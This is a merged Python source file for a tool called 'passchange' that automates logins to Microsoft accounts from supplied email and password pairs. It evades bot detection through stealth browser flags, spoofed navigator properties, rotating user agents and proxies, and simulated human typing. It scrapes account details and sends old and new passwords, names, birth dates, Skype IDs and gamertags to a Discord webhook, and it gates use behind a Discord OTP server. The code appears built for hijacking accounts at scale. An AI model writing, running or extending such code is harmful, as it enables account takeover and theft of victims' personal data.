#!/usr/bin/env python3
"""
Combined single-file `main.py` for passchange
This monolithic file merges:
- existing `main.py` (console flow)
- `run.py` startup helpers
- `tempmail.py`
- all `automation/*.py` modules (except advanced_exe_builder.py)
- all `gui/*.py` modules
- all `utils/*.py` modules

Notes:
- Internal cross-module imports have been removed since everything lives in this file.
- The original `main.py` was backed up to `main.py.bak` before this change.
"""

# Standard / general imports
import sys
import os
import json
import time
import random
import string
import threading
import platform
import traceback
from typing import Tuple
from getpass import getpass
from io import BytesIO
from PIL import Image
import re

# HTTP / requests
import requests

# Proxy support
import zipfile
import tempfile
import concurrent.futures
try:
    import socks  # PySocks — needed for requests SOCKS proxy support
    _SOCKS_AVAILABLE = True
except ImportError:
    _SOCKS_AVAILABLE = False

# Selenium & webdriver
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
from selenium.webdriver.support.ui import WebDriverWait, Select
from selenium.webdriver.support import expected_conditions as EC
from selenium.common.exceptions import TimeoutException
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from webdriver_manager.chrome import ChromeDriverManager

# GUI (optional — not needed when running as a bot/headless)
try:
    import tkinter as tk
    from tkinter import messagebox, filedialog
    import customtkinter as ctk
    _GUI_AVAILABLE = True
except Exception:
    tk = None
    ctk = None
    messagebox = None
    filedialog = None
    _GUI_AVAILABLE = False

# third-party
import pycountry

# -----------------------------
# utils: api_client.py
# -----------------------------
class APIClient:
    def __init__(self, base_url: str = "http://212.132.120.102:14307"):
        self.base_url = base_url

    def check_authorization(self, user_id: str) -> Tuple[bool, str]:
        try:
            response = requests.post(
                f"{self.base_url}/check_auth",
                json={"user_id": user_id},
                timeout=5
            )

            if response.status_code == 200:
                data = response.json()
                if data.get("authorized"):
                    return True, "User is authorized"
                else:
                    return False, "User is not authorized"
            else:
                return False, f"Server error: {response.status_code}"

        except requests.exceptions.ConnectionError:
            return False, "Cannot connect to authentication server. Make sure the Discord bot is running."
        except requests.exceptions.Timeout:
            return False, "Connection timeout. Server is not responding."
        except Exception as e:
            return False, f"Error: {str(e)}"

    def request_otp(self, user_id: str) -> Tuple[bool, str]:
        try:
            response = requests.post(
                f"{self.base_url}/request_otp",
                json={"user_id": user_id},
                timeout=5
            )

            if response.status_code == 200:
                data = response.json()
                return True, data.get("message", "OTP sent to your Discord DM")
            elif response.status_code == 403:
                return False, "User is not authorized"
            else:
                data = response.json()
                return False, data.get("error", "Failed to request OTP")

        except requests.exceptions.ConnectionError:
            return False, "Cannot connect to authentication server"
        except requests.exceptions.Timeout:
            return False, "Connection timeout"
        except Exception as e:
            return False, f"Error: {str(e)}"

    def verify_otp(self, user_id: str, otp: str) -> Tuple[bool, str]:
        try:
            response = requests.post(
                f"{self.base_url}/verify_otp",
                json={"user_id": user_id, "otp": otp},
                timeout=5
            )

            if response.status_code == 200:
                data = response.json()
                return data.get("success", False), data.get("message", "")
            else:
                data = response.json()
                return False, data.get("error", "Failed to verify OTP")

        except requests.exceptions.ConnectionError:
            return False, "Cannot connect to authentication server"
        except requests.exceptions.Timeout:
            return False, "Connection timeout"
        except Exception as e:
            return False, f"Error: {str(e)}"

    def health_check(self) -> bool:
        try:
            response = requests.get(f"{self.base_url}/health", timeout=2)
            return response.status_code == 200
        except:
            return False


# -----------------------------
# Async API client (aiohttp) to be used by async servers/bots
# -----------------------------
try:
    import aiohttp
    import asyncio

    class AsyncAPIClient:
        def __init__(self, base_url: str = "http://212.132.120.102:14307"):
            self.base_url = base_url

        async def _post(self, path: str, payload: dict, timeout: int = 5):
            url = f"{self.base_url}{path}"
            try:
                async with aiohttp.ClientSession() as session:
                    async with session.post(url, json=payload, timeout=aiohttp.ClientTimeout(total=timeout)) as resp:
                        data = await resp.json()
                        return resp.status, data
            except Exception as e:
                return None, {"error": str(e)}

        async def check_authorization(self, user_id: str):
            status, data = await self._post("/check_auth", {"user_id": user_id})
            if status == 200:
                return data.get("authorized", False), data.get("message", "")
            return False, data.get("error", "Request failed")

        async def request_otp(self, user_id: str):
            status, data = await self._post("/request_otp", {"user_id": user_id})
            if status == 200:
                return True, data.get("message", "OTP sent")
            elif status == 403:
                return False, "User is not authorized"
            return False, data.get("error", "Failed to request OTP")

        async def verify_otp(self, user_id: str, otp: str):
            status, data = await self._post("/verify_otp", {"user_id": user_id, "otp": otp})
            if status == 200:
                return data.get("success", False), data.get("message", "")
            return False, data.get("error", "Failed to verify OTP")

except Exception:
    # aiohttp not available or import failed; AsyncAPIClient will not be usable
    AsyncAPIClient = None

# -----------------------------
# utils: password_generator.py
# -----------------------------

def generate_shulker_password() -> str:
    random_numbers = ''.join([str(random.randint(0, 9)) for _ in range(7)])
    return f"FlowCloud{random_numbers}"


def generate_custom_password(prefix: str = "FlowCloud", length: int = 7) -> str:
    random_numbers = ''.join([str(random.randint(0, 9)) for _ in range(length)])
    return f"{prefix}{random_numbers}"

# -----------------------------
# Discord logging hook (callable set by the bot to forward logs to a log channel)
# The hook should be a callable like: hook(title: str, message: str, image_bytes: bytes | None = None, filename: str | None = None)
# It's safe to be called from background threads (bot will use run_coroutine_threadsafe)
discord_log_hook = None

def set_discord_log_hook(hook):
    """Set a hook callable used to forward runtime logs to Discord (log channel).
    Example usage from bot: core.set_discord_log_hook(lambda t,m,img,fname: asyncio.run_coroutine_threadsafe(post_log_embed(bot, t, m, img, fname), bot.loop))
    """
    global discord_log_hook
    discord_log_hook = hook


def _log_to_discord(title: str, message: str, image_bytes: bytes = None, filename: str = None):
    try:
        if discord_log_hook:
            discord_log_hook(title, message, image_bytes, filename)
    except Exception:
        # Never raise from logging
        pass


def screenshot_and_log(driver, title: str, message: str, filename_prefix: str = "screenshot"):
    """Take screenshot via Selenium driver and forward it to the discord log hook.
    Safe to call from worker threads.
    """
    try:
        png = driver.get_screenshot_as_png()
        _log_to_discord(title, message, png, f"{filename_prefix}.png")
    except Exception:
        # Silently ignore screenshot failures
        pass

# -----------------------------
# utils: session_manager.py
# -----------------------------
SESSION_FILE = "user_session.json"

def save_session(user_id: str):
    try:
        with open(SESSION_FILE, 'w') as f:
            json.dump({"user_id": user_id}, f)
        return True
    except Exception as e:
        print(f"Failed to save session: {e}")
        return False


def load_session():
    try:
        if os.path.exists(SESSION_FILE):
            with open(SESSION_FILE, 'r') as f:
                data = json.load(f)
                return data.get("user_id")
        return None
    except Exception as e:
        print(f"Failed to load session: {e}")
        return None


def clear_session():
    try:
        if os.path.exists(SESSION_FILE):
            os.remove(SESSION_FILE)
        return True
    except Exception as e:
        print(f"Failed to clear session: {e}")
        return False


def has_saved_session():
    return os.path.exists(SESSION_FILE)

# -----------------------------
# tempmail.py (merged)
# -----------------------------
BASE_URL = "https://api.mail.tm"

def random_name(length=10):
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=length))


def get_domains():
    r = requests.get(f"{BASE_URL}/domains")
    return r.json()['hydra:member'][0]['domain']


def register_account(email, password):
    payload = {"address": email, "password": password}
    r = requests.post(f"{BASE_URL}/accounts", json=payload)
    return r.status_code in [201, 422]


def get_token(email, password):
    payload = {"address": email, "password": password}
    r = requests.post(f"{BASE_URL}/token", json=payload)
    return r.json().get('token')


def get_messages(token):
    headers = {"Authorization": f"Bearer {token}"}
    r = requests.get(f"{BASE_URL}/messages", headers=headers)
    return r.json().get('hydra:member', [])


def read_message(token, message_id):
    headers = {"Authorization": f"Bearer {token}"}
    r = requests.get(f"{BASE_URL}/messages/{message_id}", headers=headers)
    return r.json()


def generate_temp_mail_account():
    username = random_name()
    password = random_name(12)
    domain = get_domains()
    email = f"{username}@{domain}"
    register_account(email, password)
    token = get_token(email, password)
    return email, password, token


def wait_for_emails(token, expected_count=2, timeout=90, interval=5):
    attempts = timeout // interval
    for _ in range(attempts):
        inbox = get_messages(token)
        if len(inbox) >= expected_count:
            return inbox[:expected_count]
        time.sleep(interval)
    return get_messages(token)


def extract_otp(text):
    match = re.search(r'\b\d{6}\b', text)
    return match.group(0) if match else None


def get_otp_from_first_email(token):
    emails = wait_for_emails(token, expected_count=1)

    if not emails:
        print("❌ No email received.")
        return None

    msg = read_message(token, emails[0]['id'])
    otp = extract_otp(msg.get('text', ''))

    if otp:
        print("🔐 Extracted OTP:", otp)
    else:
        print("❌ OTP not found in email.")

    return otp


def print_second_email(token, emails):
    if len(emails) < 2:
        print("❌ Less than 2 emails available.")
        return

    msg = read_message(token, emails[1]['id'])
    print("\n📧 Full Email Content (2nd Email):\n")
    print(msg.get('text',''))


def extract_specific_link(text):
    lines = text.splitlines()
    for i, line in enumerate(lines):
        if "Click this link to reset your password:" in line:
            for j in range(i + 1, len(lines)):
                next_line = lines[j].strip()
                if next_line.startswith("http"):
                    return next_line
    return None

# ============================================================
# PROXY MANAGEMENT
# ============================================================

PROXY_FILE = "proxies.json"
_proxy_pool: list = []          # list of validated proxy dicts
_proxy_index: int = 0
_proxy_lock = threading.Lock()

# Test URL used for validation — lightweight, fast, globally reachable
_PROXY_TEST_URL = "http://httpbin.org/ip"
_PROXY_TEST_TIMEOUT = 8         # seconds per attempt


def parse_proxy_string(raw: str) -> dict:
    """
    Parse a proxy string into a normalised dict.

    Accepted formats
    ----------------
    host:port
    host:port:user:pass
    user:pass@host:port
    scheme://host:port
    scheme://user:pass@host:port

    Returns dict with keys: host, port, user, password, scheme (http/socks5/socks4/auto)
    Returns None on parse failure.
    """
    raw = raw.strip()
    if not raw:
        return None

    scheme = "auto"

    # Strip explicit scheme
    for s in ("socks5://", "socks4://", "http://", "https://"):
        if raw.lower().startswith(s):
            scheme = s.rstrip("://").lower()
            if scheme == "https":
                scheme = "http"
            raw = raw[len(s):]
            break

    # user:pass@host:port
    if "@" in raw:
        credentials, hostpart = raw.rsplit("@", 1)
        if ":" in credentials:
            user, password = credentials.split(":", 1)
        else:
            user, password = credentials, ""
    else:
        user = password = ""
        hostpart = raw

    # host:port  OR  host:port:user:pass  (legacy comma format)
    parts = hostpart.split(":")
    if len(parts) == 2:
        host, port_str = parts
    elif len(parts) == 4 and not user:
        # host:port:user:pass
        host, port_str, user, password = parts
    elif len(parts) >= 2:
        host, port_str = parts[0], parts[1]
    else:
        return None

    try:
        port = int(port_str)
    except ValueError:
        return None

    if not host:
        return None

    return {
        "host": host,
        "port": port,
        "user": user,
        "password": password,
        "scheme": scheme,       # "http" | "socks5" | "socks4" | "auto"
        "raw": f"{host}:{port}:{user}:{password}" if user else f"{host}:{port}",
    }


def _try_proxy_request(proxy_url: str, timeout: int) -> bool:
    """Attempt a GET through a proxy URL like 'http://host:port'."""
    try:
        resp = requests.get(
            _PROXY_TEST_URL,
            proxies={"http": proxy_url, "https": proxy_url},
            timeout=timeout,
        )
        return resp.status_code == 200
    except Exception:
        return False


def _proxy_score(latency_ms: int, scheme: str) -> int:
    """
    Score a proxy 0-100 based on latency and protocol.

    Scoring table (latency component):
      ≤ 100ms  → 95
      200ms    → ~85
      500ms    → ~60
      1000ms   → ~40   ← "mid / decent"
      1500ms   → ~25
      2000ms+  → 10

    Formula: 100 * e^(-latency/2000), floored at 10, ceiled at 95.
    Then protocol bonus: socks5 +5, socks4 +2, http ±0.
    Final result clamped to [1, 100].
    """
    import math
    base = max(10, min(95, int(100 * math.exp(-latency_ms / 2000))))
    bonus = {"socks5": 5, "socks4": 2}.get(scheme, 0)
    return max(1, min(100, base + bonus))


def _score_bar(score: int) -> str:
    """Return a visual 10-block bar + percentage, e.g. '████████░░ 80%'"""
    filled = round(score / 10)
    bar = "█" * filled + "░" * (10 - filled)
    return f"{bar} **{score}%**"


def validate_proxy(proxy: dict, timeout: int = _PROXY_TEST_TIMEOUT) -> dict:
    """
    Validate a proxy dict and auto-detect its type.

    Returns the proxy dict (with detected scheme, latency_ms, score) if valid,
    or None if the proxy is dead / unreachable.
    """
    host = proxy["host"]
    port = proxy["port"]
    user = proxy.get("user", "")
    pwd  = proxy.get("password", "")
    auth = f"{user}:{pwd}@" if user else ""
    scheme = proxy.get("scheme", "auto")

    # Build candidate proxy URLs in priority order
    if scheme == "auto":
        candidates = [
            ("http",   f"http://{auth}{host}:{port}"),
            ("socks5", f"socks5://{auth}{host}:{port}"),
            ("socks4", f"socks4://{auth}{host}:{port}"),
        ]
    else:
        candidates = [(scheme, f"{scheme}://{auth}{host}:{port}")]

    start = time.monotonic()
    for detected_scheme, proxy_url in candidates:
        if _try_proxy_request(proxy_url, timeout):
            latency_ms = int((time.monotonic() - start) * 1000)
            score = _proxy_score(latency_ms, detected_scheme)
            return {**proxy, "scheme": detected_scheme, "latency_ms": latency_ms, "score": score}

    return None


def validate_all_proxies(
    proxy_list: list,
    timeout: int = _PROXY_TEST_TIMEOUT,
    max_workers: int = 80,
) -> list:
    """
    Validate a list of proxy dicts concurrently.

    Returns only the valid ones, sorted by latency (fastest first).
    """
    if not proxy_list:
        return []

    valid = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=min(max_workers, len(proxy_list))) as pool:
        futures = {pool.submit(validate_proxy, p, timeout): p for p in proxy_list}
        for fut in concurrent.futures.as_completed(futures):
            result = fut.result()
            if result:
                valid.append(result)

    valid.sort(key=lambda p: p.get("score", 0), reverse=True)
    return valid


def load_proxies() -> list:
    """Load proxy list from PROXY_FILE. Returns [] if file missing."""
    try:
        if os.path.exists(PROXY_FILE):
            with open(PROXY_FILE, "r") as f:
                return json.load(f)
    except Exception as e:
        print(f"⚠️  Failed to load proxies: {e}")
    return []


def save_proxies(proxies: list):
    """Persist proxy list to PROXY_FILE."""
    try:
        with open(PROXY_FILE, "w") as f:
            json.dump(proxies, f, indent=2)
    except Exception as e:
        print(f"⚠️  Failed to save proxies: {e}")


def add_raw_proxies(raw_lines: list) -> dict:
    """
    Parse, validate, deduplicate and persist a list of raw proxy strings.

    Returns a summary dict: {added, duplicate, invalid, total_valid}
    """
    global _proxy_pool

    parsed   = []
    invalid  = 0
    for line in raw_lines:
        p = parse_proxy_string(line)
        if p:
            parsed.append(p)
        else:
            invalid += 1

    # Validate concurrently
    valid = validate_all_proxies(parsed)

    # Deduplicate against existing pool
    existing_keys = {(p["host"], p["port"]) for p in _proxy_pool}
    new_proxies   = [p for p in valid if (p["host"], p["port"]) not in existing_keys]
    duplicate     = len(valid) - len(new_proxies)

    with _proxy_lock:
        _proxy_pool.extend(new_proxies)
        save_proxies(_proxy_pool)

    return {
        "added":       len(new_proxies),
        "duplicate":   duplicate,
        "invalid":     invalid + (len(parsed) - len(valid)),
        "total_valid": len(_proxy_pool),
    }


def reload_proxy_pool():
    """Load proxies from disk into the in-memory pool."""
    global _proxy_pool
    with _proxy_lock:
        _proxy_pool = load_proxies()


def get_next_proxy() -> dict | None:
    """
    Return the next proxy from the pool in round-robin order.
    Returns None if the pool is empty (direct connection will be used).
    """
    global _proxy_index
    with _proxy_lock:
        if not _proxy_pool:
            return None
        proxy = _proxy_pool[_proxy_index % len(_proxy_pool)]
        _proxy_index += 1
        return proxy


def remove_proxy(host: str, port: int):
    """Remove a specific proxy from the pool and persist."""
    global _proxy_pool
    with _proxy_lock:
        _proxy_pool = [p for p in _proxy_pool if not (p["host"] == host and p["port"] == port)]
        save_proxies(_proxy_pool)


def get_proxy_pool_info() -> dict:
    """Return a summary of the current proxy pool."""
    with _proxy_lock:
        total = len(_proxy_pool)
        by_type = {}
        for p in _proxy_pool:
            s = p.get("scheme", "unknown")
            by_type[s] = by_type.get(s, 0) + 1
    return {"total": total, "by_type": by_type}


def _build_chrome_auth_extension(host: str, port: int, username: str, password: str) -> str:
    """
    Create a temporary Chrome extension (.zip) that handles proxy authentication.
    Returns the path to the zip file.
    """
    manifest = json.dumps({
        "version": "1.0.0",
        "manifest_version": 2,
        "name": "Proxy Auth",
        "permissions": [
            "proxy", "tabs", "unlimitedStorage", "storage",
            "<all_urls>", "webRequest", "webRequestBlocking"
        ],
        "background": {"scripts": ["background.js"]},
        "minimum_chrome_version": "22.0.0",
    })

    background_js = f"""
var config = {{
    mode: "fixed_servers",
    rules: {{
        singleProxy: {{
            scheme: "http",
            host: "{host}",
            port: parseInt({port})
        }},
        bypassList: ["localhost"]
    }}
}};
chrome.proxy.settings.set({{value: config, scope: "regular"}}, function() {{}});
function callbackFn(details) {{
    return {{authCredentials: {{username: "{username}", password: "{password}"}}}};
}}
chrome.webRequest.onAuthRequired.addListener(callbackFn, {{urls: ["<all_urls>"]}}, ["blocking"]);
"""

    fd, path = tempfile.mkstemp(suffix=".zip")
    os.close(fd)
    with zipfile.ZipFile(path, "w") as zf:
        zf.writestr("manifest.json", manifest)
        zf.writestr("background.js", background_js)
    return path


# Initialise pool on module load
reload_proxy_pool()


# -----------------------------
# Human-like interaction helpers
# -----------------------------

# Realistic Windows/Mac/Linux Chrome user-agents — rotated per session
_USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_4) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
]

# Realistic window resolutions (avoid exact 1920x1080 bot fingerprint)
_WINDOW_SIZES = [
    "1366x768", "1440x900", "1536x864", "1600x900",
    "1280x800", "1920x1080", "1280x720", "1024x768",
]


def human_type(element, text: str, min_delay: float = 0.05, max_delay: float = 0.18):
    """
    Type text into a Selenium element character-by-character with random delays,
    simulating real human typing speed. Occasionally makes a typo and corrects it.
    """
    for i, char in enumerate(text):
        # Very rarely introduce a typo on alphanumeric chars (2% chance)
        if char.isalpha() and random.random() < 0.02 and i < len(text) - 1:
            wrong = random.choice(string.ascii_lowercase)
            element.send_keys(wrong)
            time.sleep(random.uniform(0.08, 0.15))
            element.send_keys(Keys.BACKSPACE)
            time.sleep(random.uniform(0.06, 0.12))
        element.send_keys(char)
        time.sleep(random.uniform(min_delay, max_delay))
    # Brief pause after finishing, like a human hesitating before pressing Enter
    time.sleep(random.uniform(0.2, 0.5))


def random_sleep(base: float = 1.0, jitter: float = 0.8):
    """Sleep for base ± jitter seconds. Prevents mechanical fixed-interval patterns."""
    duration = base + random.uniform(-jitter * 0.5, jitter)
    time.sleep(max(0.1, duration))


# -----------------------------
# automation/driver.py -> create_driver
# -----------------------------

def create_driver(headless=True, proxy: dict = None):
    options = Options()
    if headless:
        options.add_argument("--headless=new")
    else:
        options.add_argument("--start-minimized")

    # --- Stealth / anti-bot-detection flags ---
    options.add_argument("--disable-gpu")
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    options.add_argument("--incognito")
    options.add_argument("--disable-blink-features=AutomationControlled")
    options.add_argument("--disable-webauthn")
    options.add_argument("--disable-features=WebAuthentication,WebAuthn,IsolateOrigins,site-per-process")
    options.add_argument("--disable-infobars")
    options.add_argument("--disable-extensions")
    options.add_argument("--disable-popup-blocking")
    options.add_argument("--ignore-certificate-errors")
    options.add_argument("--allow-running-insecure-content")
    options.add_argument("--disable-web-security")
    options.add_argument("--lang=en-US,en;q=0.9")
    options.add_argument("--accept-lang=en-US,en;q=0.9")
    # Random realistic window size — avoid the dead-giveaway 1920x1080 bot default
    win_size = random.choice(_WINDOW_SIZES)
    options.add_argument(f"--window-size={win_size}")
    # Rotate user agent
    user_agent = random.choice(_USER_AGENTS)
    options.add_argument(f"user-agent={user_agent}")
    options.add_experimental_option("excludeSwitches", ["enable-automation", "enable-logging"])
    options.add_experimental_option("useAutomationExtension", False)
    # Suppress console log noise
    options.add_argument("--log-level=3")
    options.add_argument("--silent")

    # ── Proxy injection ───────────────────────────────────────────────
    _ext_path = None   # track temp extension for cleanup
    if proxy:
        h    = proxy["host"]
        p    = proxy["port"]
        user = proxy.get("user", "")
        pwd  = proxy.get("password", "")
        scheme = proxy.get("scheme", "http")

        if scheme in ("socks5", "socks4"):
            # Chrome supports SOCKS natively (no auth for SOCKS)
            options.add_argument(f"--proxy-server={scheme}://{h}:{p}")
            if user:
                print(f"⚠️  SOCKS proxy auth not supported by Chrome — connecting without credentials")
        else:
            # HTTP proxy
            if user:
                # Authenticated HTTP proxy requires a Chrome extension
                _ext_path = _build_chrome_auth_extension(h, p, user, pwd)
                options.add_extension(_ext_path)
            else:
                options.add_argument(f"--proxy-server=http://{h}:{p}")

        print(f"🌐 Using proxy: {scheme}://{h}:{p}" + (f" (auth)" if user else ""))
    # ─────────────────────────────────────────────────────────────────

    chrome_paths = [
        "/usr/bin/google-chrome",
        "/usr/bin/google-chrome-stable",
        "/usr/bin/chromium-browser",
        "/usr/bin/chromium",
        "/opt/google/chrome/chrome",
        "/snap/bin/chromium"
    ]

    for chrome_path in chrome_paths:
        if os.path.exists(chrome_path):
            options.binary_location = chrome_path
            print(f"🔍 Found Chrome at: {chrome_path}")
            break

    try:
        driver = webdriver.Chrome(
            service=Service(ChromeDriverManager().install()),
            options=options
        )
        print("✅ ChromeDriver initialized successfully")
    except Exception as e:
        print(f"❌ ChromeDriver initialization failed: {e}")
        try:
            driver = webdriver.Chrome(options=options)
            print("✅ ChromeDriver initialized with system driver")
        except Exception as e2:
            print(f"❌ System ChromeDriver also failed: {e2}")
            raise e2
    finally:
        # Clean up the temporary extension zip if we created one
        if _ext_path and os.path.exists(_ext_path):
            try:
                os.remove(_ext_path)
            except Exception:
                pass

    try:
        driver.execute_cdp_cmd(
            'Page.addScriptToEvaluateOnNewDocument',
            {
                'source': '''
                    // Hide webdriver flag
                    Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
                    // Fake chrome runtime
                    window.navigator.chrome = { runtime: {}, loadTimes: function(){}, csi: function(){}, app: {} };
                    // Fake plugins list (empty = headless giveaway)
                    Object.defineProperty(navigator, 'plugins', { get: () => [1, 2, 3, 4, 5] });
                    // Fake language
                    Object.defineProperty(navigator, 'languages', { get: () => ['en-US', 'en'] });
                    // Fake platform
                    Object.defineProperty(navigator, 'platform', { get: () => 'Win32' });
                    // Fake hardware concurrency (headless often shows 0)
                    Object.defineProperty(navigator, 'hardwareConcurrency', { get: () => 8 });
                    // Fake device memory
                    Object.defineProperty(navigator, 'deviceMemory', { get: () => 8 });
                    // Fake permissions query to avoid headless detection
                    const originalQuery = window.navigator.permissions.query;
                    window.navigator.permissions.query = (parameters) => (
                        parameters.name === 'notifications'
                            ? Promise.resolve({ state: Notification.permission })
                            : originalQuery(parameters)
                    );
                '''
            }
        )
    except Exception as e:
        print(f"⚠️  Could not set anti-detection measures: {e}")

    return driver

# -----------------------------
# automation/captcha.py -> download_captcha
# -----------------------------

def download_captcha(driver) -> BytesIO:
    try:
        captcha_img = driver.find_element(By.XPATH, '//img[contains(@src, "GetHIPData")]')
        src = captcha_img.get_attribute("src")
        response = requests.get(src)
        img = Image.open(BytesIO(response.content))
        buf = BytesIO()
        img.save(buf, format='PNG')
        buf.seek(0)
        print("🧩 CAPTCHA downloaded successfully.")
        return buf
    except Exception as e:
        print(f"❌ Failed to download CAPTCHA:  {e}")
        return None

# -----------------------------
# automation/logger.py -> send_webhook
# -----------------------------

def send_webhook(results: list, webhook_url: str):
    if not results:
        return

    content = "**✅ Password Changed Successfully For These Accounts:**\n"

    for result in results:
        content += (
            f"**Email:** `{result.get('email', 'N/A')}`\n"
            f"**New Pass:** `{result.get('new_password', 'N/A')}`\n"
            f"**Old Pass:** `{result.get('old_password', 'N/A')}`\n"
            f"**Name:** {result.get('name', 'N/A')}\n"
            f"**DOB:** {result.get('dob', 'N/A')}\n"
            f"**Region:** {result.get('region', 'N/A')}\n"
            f"**Skype ID:** `{result.get('skype_id', 'N/A')}`\n"
            f"**Skype Email:** `{result.get('skype_email', 'N/A')}`\n"
            f"**Gamertag:** `{result.get('gamertag', 'N/A')}`\n"
            "----------------------------\n"
        )

    data = {
        "username": "Password Changer",
        "avatar_url": "https://i.imgur.com/AfFp7pu.png",
        "content": content
    }

    try:
        response = requests.post(webhook_url, json=data)
        if response.status_code not in (200, 204):
            print(f"⚠️ Webhook error: {response.status_code} {response.text}")
    except Exception as e:
        print(f"❌ Failed to send webhook: {e}")

# -----------------------------
# automation/core.py -> scrape_account_info
# -----------------------------
all_countries = {country.name for country in pycountry.countries}

def scrape_account_info(email: str, password: str) -> dict:
    driver = create_driver(proxy=get_next_proxy())
    wait = WebDriverWait(driver, 20)

    # Log scrape start
    _log_to_discord("Scrape started", f"Starting scrape for {email}")

    try:
        driver.get("https://login.live.com")
        email_input = wait.until(EC.presence_of_element_located((By.ID, "usernameEntry")))
        human_type(email_input, email)
        email_input.send_keys(Keys.RETURN)
        random_sleep(2.0, 0.8)

        password_input = None

        try:
            password_input = WebDriverWait(driver, 3).until(
                EC.presence_of_element_located((By.NAME, "passwd"))
            )
            print("✅ Password input appeared directly.")

        except TimeoutException:
            print("Password input not visible, checking for alternate buttons...")
            try:
                use_password_btn = WebDriverWait(driver, 3).until(
                    EC.element_to_be_clickable((By.XPATH, "//span[contains(text(), 'Use your password')]") )
                )
                use_password_btn.click()
                print("➡️ Clicked 'Use your password'")
                # take screenshot and send to log channel
                screenshot_and_log(driver, "UI: Use password clicked", f"{email}: Clicked 'Use your password'", f"{email}_usepassword")
                password_input = WebDriverWait(driver, 5).until(
                    EC.presence_of_element_located((By.NAME, "passwd"))
                )
            except TimeoutException:
                try:
                    other_ways_btn = WebDriverWait(driver, 3).until(
                        EC.element_to_be_clickable((By.XPATH, "//span[contains(text(), 'Other ways to sign in')]") )
                    )
                    other_ways_btn.click()
                    print("➡️ Clicked 'Other ways to sign in'")
                    screenshot_and_log(driver, "UI: Other ways clicked", f"{email}: Clicked 'Other ways to sign in'", f"{email}_otherways")
                    random_sleep(1.0, 0.4)
                    use_password_btn = WebDriverWait(driver, 5).until(
                        EC.element_to_be_clickable((By.XPATH, "//span[contains(text(), 'Use your password')]") )
                    )
                    use_password_btn.click()
                    print("➡️ Clicked 'Use your password' after 'Other ways'")
                    password_input = WebDriverWait(driver, 5).until(
                        EC.presence_of_element_located((By.NAME, "passwd"))
                    )
                except TimeoutException:
                    try:
                        switch_link = WebDriverWait(driver, 3).until(
                            EC.element_to_be_clickable((By.ID, "idA_PWD_SwitchToCredPicker"))
                        )
                        switch_link.click()
                        print("➡️ Clicked 'Sign in another way'")
                        screenshot_and_log(driver, "UI: Sign in another way clicked", f"{email}: Clicked 'Sign in another way'", f"{email}_switchlink")
                        random_sleep(1.0, 0.4)
                        use_password_btn = WebDriverWait(driver, 5).until(
                            EC.element_to_be_clickable((By.XPATH, "//span[contains(text(), 'Use your password')]") )
                        )
                        use_password_btn.click()
                        print("➡️ Clicked 'Use your password' after legacy switch")
                        password_input = WebDriverWait(driver, 5).until(
                            EC.presence_of_element_located((By.NAME, "passwd"))
                        )
                    except TimeoutException:
                        print("❌ Failed to reach password input.")
                        _log_to_discord("Scrape failed", f"{email}: Could not reach password input")
                        return {"email": email, "error": "Could not reach password input"}

        password_input.send_keys(password)
        password_input.send_keys(Keys.RETURN)
        random_sleep(2.0, 0.8)

        try:
            password_input = driver.find_element(By.ID, "passwordEntry")
            if password_input.is_displayed():
                print("❌ Password input still present — likely incorrect password.")
                return {"email": email, "error": "Incorrect password"}
        except:
            print("✅ Login successful. No password error detected.")
            screenshot_and_log(driver, "Login success", f"{email}: Login successful", f"{email}_login_success")

        try:
            if "Too Many Requests" in driver.page_source:
                print("⚠️ 'Too Many Requests' detected — backing off with jitter...")
                retries = 0
                max_retries = 20
                while "Too Many Requests" in driver.page_source and retries < max_retries:
                    # Exponential backoff: 2^retry capped at 30s, plus random jitter
                    backoff = min(30, (2 ** retries)) + random.uniform(0.5, 3.0)
                    print(f"   Retry {retries+1}/{max_retries} — waiting {backoff:.1f}s")
                    time.sleep(backoff)
                    driver.refresh()
                    retries += 1
                if "Too Many Requests" in driver.page_source:
                    print("🚫 Still blocked after multiple retries. Skipping account.")
                    return {"email": email, "error": "Too Many Requests even after retry"}
        except:
            print("✅ No rate limit detected. Proceeding normally.")

        try:
            security_next_btn = WebDriverWait(driver, 5).until(
                EC.element_to_be_clickable((By.ID, "iLandingViewAction"))
            )
            print("🔒 Security info change screen found. Clicking 'Next'...")
            security_next_btn.click()
            random_sleep(1.5, 0.5)
        except:
            print("✅ No security prompt detected. Continuing...")

        try:
            stay_signed_in_yes = WebDriverWait(driver, 5).until(
                EC.element_to_be_clickable((By.CSS_SELECTOR, 'button[data-testid="primaryButton"]'))
            )
            print("🔄 'Stay signed in?' prompt detected. Confirming...")
            stay_signed_in_yes.click()
            random_sleep(1.5, 0.5)
        except:
            # Prompt simply didn't appear — that's fine, continue normally
            print("✅ No 'Stay signed in?' prompt. Continuing...")

        try:
            close_button = WebDriverWait(driver, 5).until(
                EC.element_to_be_clickable((By.XPATH, '//button[@aria-label="Close"]'))
            )
            print("🛡️ Security modal detected. Closing it...")
            close_button.click()
            random_sleep(1.0, 0.4)
        except:
            print("✅ No security modal found. Navigating to profile...")

